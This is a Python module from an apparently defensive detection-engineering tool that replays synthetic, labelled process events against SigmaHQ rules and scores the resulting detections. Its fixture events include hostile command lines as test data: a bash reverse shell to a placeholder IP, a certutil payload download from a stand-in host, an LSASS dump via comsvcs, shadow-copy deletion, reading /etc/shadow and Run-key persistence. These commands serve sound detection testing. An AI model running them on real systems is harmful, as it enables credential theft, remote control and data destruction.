"""Offline Detection Replay Engine (Sigma YAML + Elastic-style metadata + YARA in-memory) (Phase 9.3).

Evaluates real ingested SigmaHQ rules against realistic synthetic + control telemetry
fixtures with ground-truth labels (TP/FP/FN/TN), deduplication, tuning suppression, and
real in-memory yara-python 4.5.4 scans. ZERO live host scanning or remediation.
"""

from __future__ import annotations

import hashlib
import time
from typing import Any

from shield_rca.v3.detection_engineering.alert_manager import compute_alert_fingerprint, matches_suppression
from shield_rca.v3.detection_engineering.models import AlertState, ReplayEvent
from shield_rca.v3.detection_engineering.repository import DetectionRepository
from shield_rca.v3.detection_engineering.sigma_engine import evaluate_sigma_rule_detailed, evaluate_sigma_rule_on_event
from shield_rca.v3.detection_engineering.yara_engine import run_synthetic_yara_scan


def _now_utc() -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def build_offline_replay_events() -> list[ReplayEvent]:
    """Curated, harmless synthetic attack-chain + benign control telemetry events."""
    ts = _now_utc()
    return [
        # --- Malicious scenario events ---
        ReplayEvent(
            event_id="evt_ps_encoded_01", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-01",
            scenario_id="SC-01_ENCODED_POWERSHELL", is_malicious_label=True, expected_technique="T1059.001",
            fields={
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "OriginalFileName": "PowerShell.EXE",
                "CommandLine": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgA",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_lsass_dump_02", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-01",
            scenario_id="SC-02_LSASS_CRED_DUMP", is_malicious_label=True, expected_technique="T1003.001",
            fields={
                "Image": r"C:\Windows\System32\rundll32.exe",
                "OriginalFileName": "RUNDLL32.EXE",
                "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 644 C:\Temp\lsass.dmp full",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_shadow_del_03", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-02",
            scenario_id="SC-03_RANSOMWARE_SHADOW_DELETE", is_malicious_label=True, expected_technique="T1490",
            fields={
                "Image": r"C:\Windows\System32\vssadmin.exe",
                "OriginalFileName": "VSSADMIN.EXE",
                "CommandLine": "vssadmin.exe delete shadows /all /quiet",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_certutil_dl_04", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-02",
            scenario_id="SC-04_CERTUTIL_INGRESS_TOOL", is_malicious_label=True, expected_technique="T1105",
            fields={
                "Image": r"C:\Windows\System32\certutil.exe",
                "OriginalFileName": "CertUtil.exe",
                "CommandLine": "certutil.exe -urlcache -split -f http://invalid.example/payload.bin C:\\Temp\\a.bin",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_whoami_disc_05", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-03",
            scenario_id="SC-05_RECON_WHOAMI_PRIV", is_malicious_label=True, expected_technique="T1033",
            fields={
                "Image": r"C:\Windows\System32\whoami.exe",
                "OriginalFileName": "whoami.exe",
                "CommandLine": "whoami.exe /priv",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_linux_revsh_06", timestamp=ts, source_type="process_creation",
            product="linux", category="process_creation", host="lnx-lab-01",
            scenario_id="SC-06_LINUX_REVERSE_SHELL", is_malicious_label=True, expected_technique="T1059.004",
            fields={
                "Image": "/bin/bash",
                "CommandLine": "bash -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'",
                "ParentImage": "/usr/sbin/sshd",
            },
        ),
        ReplayEvent(
            event_id="evt_linux_passwd_07", timestamp=ts, source_type="process_creation",
            product="linux", category="process_creation", host="lnx-lab-01",
            scenario_id="SC-07_LINUX_SHADOW_READ", is_malicious_label=True, expected_technique="T1003.008",
            fields={
                "Image": "/usr/bin/cat",
                "CommandLine": "cat /etc/shadow",
                "ParentImage": "/bin/bash",
            },
        ),
        ReplayEvent(
            event_id="evt_reg_run_08", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-lab-03",
            scenario_id="SC-08_PERSIST_REG_RUN", is_malicious_label=True, expected_technique="T1547.001",
            fields={
                "Image": r"C:\Windows\System32\reg.exe",
                "OriginalFileName": "reg.exe",
                "CommandLine": r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /t REG_SZ /d C:\Temp\u.exe /f",
                "ParentImage": r"C:\Windows\System32\cmd.exe",
            },
        ),
        # --- Benign control events ---
        ReplayEvent(
            event_id="evt_benign_notepad_01", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-corp-01",
            scenario_id="CTRL-01_BENIGN_NOTEPAD", is_malicious_label=False,
            fields={
                "Image": r"C:\Windows\System32\notepad.exe",
                "OriginalFileName": "NOTEPAD.EXE",
                "CommandLine": r"notepad.exe C:\Users\demo\notes.txt",
                "ParentImage": r"C:\Windows\explorer.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_benign_chrome_02", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-corp-01",
            scenario_id="CTRL-02_BENIGN_BROWSER", is_malicious_label=False,
            fields={
                "Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                "OriginalFileName": "chrome.exe",
                "CommandLine": "chrome.exe --profile-directory=Default",
                "ParentImage": r"C:\Windows\explorer.exe",
            },
        ),
        ReplayEvent(
            event_id="evt_benign_linux_ls_03", timestamp=ts, source_type="process_creation",
            product="linux", category="process_creation", host="lnx-corp-01",
            scenario_id="CTRL-03_BENIGN_LS", is_malicious_label=False,
            fields={
                "Image": "/bin/ls",
                "CommandLine": "ls -la /var/log",
                "ParentImage": "/bin/bash",
            },
        ),
        ReplayEvent(
            event_id="evt_benign_git_04", timestamp=ts, source_type="process_creation",
            product="windows", category="process_creation", host="win-corp-02",
            scenario_id="CTRL-04_BENIGN_GIT_STATUS", is_malicious_label=False,
            fields={
                "Image": r"C:\Program Files\Git\cmd\git.exe",
                "OriginalFileName": "git.exe",
                "CommandLine": "git status --short",
                "ParentImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            },
        ),
    ]


def run_offline_replay(
    repo: DetectionRepository,
    *,
    max_sigma_rules: int = 120,
    include_duplicate_pass: bool = False,
) -> dict[str, Any]:
    """Execute bounded offline SigmaHQ replay + synthetic in-memory YARA scan."""
    t0 = time.perf_counter()
    started = _now_utc()
    run_id = "rep_" + hashlib.sha256(f"{started}|{max_sigma_rules}|{time.perf_counter_ns()}".encode()).hexdigest()[:12]

    # Select targeted real Sigma process_creation rules from active repo
    con = repo._connect()
    try:
        rows = con.execute(
            """
            SELECT rule_uid, rule_id, title, source_id, rule_format, severity,
                   logsource_product, logsource_category, attack_techniques, raw_snippet
            FROM detection_rules
            WHERE source_id = 'sigma_hq'
              AND is_deprecated = 0
              AND logsource_category = 'process_creation'
              AND (
                LOWER(title) LIKE '%comsvcs%' OR LOWER(title) LIKE '%minidump%'
                OR LOWER(title) LIKE '%vssadmin%' OR LOWER(title) LIKE '%shadow%'
                OR LOWER(title) LIKE '%certutil%' OR LOWER(title) LIKE '%encoded%'
                OR LOWER(title) LIKE '%whoami%' OR LOWER(title) LIKE '%reverse shell%'
                OR LOWER(title) LIKE '%shadow%' OR LOWER(title) LIKE '%/etc/shadow%'
                OR LOWER(title) LIKE '%registry run%' OR LOWER(title) LIKE '%run key%'
                OR severity IN ('CRITICAL', 'HIGH')
              )
            ORDER BY
              CASE WHEN LOWER(title) LIKE '%comsvcs%' OR LOWER(title) LIKE '%vssadmin%'
                     OR LOWER(title) LIKE '%certutil%' OR LOWER(title) LIKE '%whoami%'
                     OR LOWER(title) LIKE '%shadow%' OR LOWER(title) LIKE '%encoded%'
                     OR LOWER(title) LIKE '%reverse shell%' OR LOWER(title) LIKE '%run%'
                   THEN 0 ELSE 1 END,
              rule_uid ASC
            LIMIT ?
            """,
            (max_sigma_rules,),
        ).fetchall()
    finally:
        con.close()

    import json as _json
    active_rules = [dict(r) for r in rows]
    events = build_offline_replay_events()
    if include_duplicate_pass:
        events = events + events[:2]  # Demonstrate deterministic deduplication
    suppressions = repo.list_suppressions(active_only=True)

    raw_matches = 0
    alerts_created = 0
    alerts_dedup = 0
    matched_event_ids: set[str] = set()
    event_hits_detail: dict[str, list[str]] = {}
    rule_hit_counts: dict[str, int] = {}
    status_counts: dict[str, int] = {"MATCH": 0, "NO_MATCH": 0, "INSUFFICIENT_FIELDS": 0, "UNSUPPORTED": 0, "ERROR": 0, "NOT_EVALUATED": 0}

    for ev in events:
        for rule in active_rules:
            if rule["logsource_product"] and rule["logsource_product"] != ev.product:
                status_counts["NOT_EVALUATED"] += 1
                continue
            if not rule["raw_snippet"] or len(rule["raw_snippet"]) >= 7990:
                status_counts["UNSUPPORTED"] += 1
                continue
            ev_res = evaluate_sigma_rule_detailed(rule["raw_snippet"], ev.fields)
            st_code = ev_res["status"]
            status_counts[st_code] = status_counts.get(st_code, 0) + 1
            if st_code == "MATCH":
                raw_matches += 1
                matched_event_ids.add(ev.event_id)
                event_hits_detail.setdefault(ev.event_id, []).append(rule["title"])
                rule_hit_counts[rule["rule_id"]] = rule_hit_counts.get(rule["rule_id"], 0) + 1
                sup = matches_suppression(suppressions, rule["rule_id"], ev.host)
                state = AlertState.SUPPRESSED.value if sup else AlertState.NEW.value
                techs = _json.loads(rule["attack_techniques"]) if isinstance(rule["attack_techniques"], str) else rule["attack_techniques"]
                fp = compute_alert_fingerprint(rule["rule_id"], ev.event_id, ev.host)
                sev = rule["severity"]
                conf = 0.85 if sev == "CRITICAL" else (0.75 if sev == "HIGH" else (0.60 if sev == "MEDIUM" else 0.45))
                alert_doc = {
                    "alert_id": f"alt_{fp[:16]}",
                    "fingerprint": fp,
                    "run_id": run_id,
                    "rule_uid": rule["rule_uid"],
                    "rule_id": rule["rule_id"],
                    "rule_title": rule["title"],
                    "source_id": rule["source_id"],
                    "rule_format": rule["rule_format"],
                    "severity": sev,
                    "confidence": conf,
                    "state": state,
                    "host": ev.host,
                    "scenario_id": ev.scenario_id,
                    "event_id": ev.event_id,
                    "is_malicious_ground_truth": ev.is_malicious_label,
                    "attack_techniques": techs,
                    "evidence_json": {
                        "event_fields": ev.fields,
                        "expected_technique": ev.expected_technique,
                        "matched_offline": True,
                        "safe_mode": True,
                    },
                    "first_seen_at": started,
                    "last_seen_at": started,
                    "suppressed_by": sup["suppression_id"] if sup else None,
                }
                created, _aid = repo.upsert_alert(alert_doc)
                if created:
                    alerts_created += 1
                else:
                    alerts_dedup += 1

    # Event-level confusion matrix (deduplicated by event_id)
    uniq_events = {ev.event_id: ev for ev in events}
    tp = sum(1 for eid, ev in uniq_events.items() if ev.is_malicious_label and eid in matched_event_ids)
    fn = sum(1 for eid, ev in uniq_events.items() if ev.is_malicious_label and eid not in matched_event_ids)
    fp_cnt = sum(1 for eid, ev in uniq_events.items() if (not ev.is_malicious_label) and eid in matched_event_ids)
    tn = sum(1 for eid, ev in uniq_events.items() if (not ev.is_malicious_label) and eid not in matched_event_ids)

    # Real in-memory YARA compilation & synthetic fixture scan
    yara_res = run_synthetic_yara_scan()
    latency_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    completed = _now_utc()

    rec = {
        "run_id": run_id,
        "started_at": started,
        "completed_at": completed,
        "replay_mode": "OFFLINE_SIGMA_PLUS_SYNTHETIC_YARA",
        "events_evaluated": len(events),
        "malicious_events": sum(1 for ev in uniq_events.values() if ev.is_malicious_label),
        "benign_events": sum(1 for ev in uniq_events.values() if not ev.is_malicious_label),
        "rules_evaluated": len(active_rules),
        "raw_matches": raw_matches,
        "alerts_created": alerts_created,
        "alerts_deduplicated": alerts_dedup,
        "true_positives": tp,
        "false_positives": fp_cnt,
        "false_negatives": fn,
        "true_negatives": tn,
        "yara_rules_compiled": yara_res["rules_compiled"],
        "yara_fixtures_scanned": yara_res["fixtures_scanned"],
        "yara_fixture_hits": yara_res["fixture_hits"],
        "latency_ms": latency_ms,
        "details_json": {
            "event_hits": {k: v[:5] for k, v in event_hits_detail.items()},
            "eval_status_counts": status_counts,
            "yara_scan": yara_res,
            "precision": round(tp / max(1, tp + fp_cnt), 4),
            "recall": round(tp / max(1, tp + fn), 4),
            "specificity": round(tn / max(1, tn + fp_cnt), 4),
            "balanced_accuracy": round(0.5 * ((tp / max(1, tp + fn)) + (tn / max(1, tn + fp_cnt))), 4),
            "safe_mode": True,
            "host_scan_performed": False,
        },
    }
    repo.insert_replay_run(rec)
    return rec
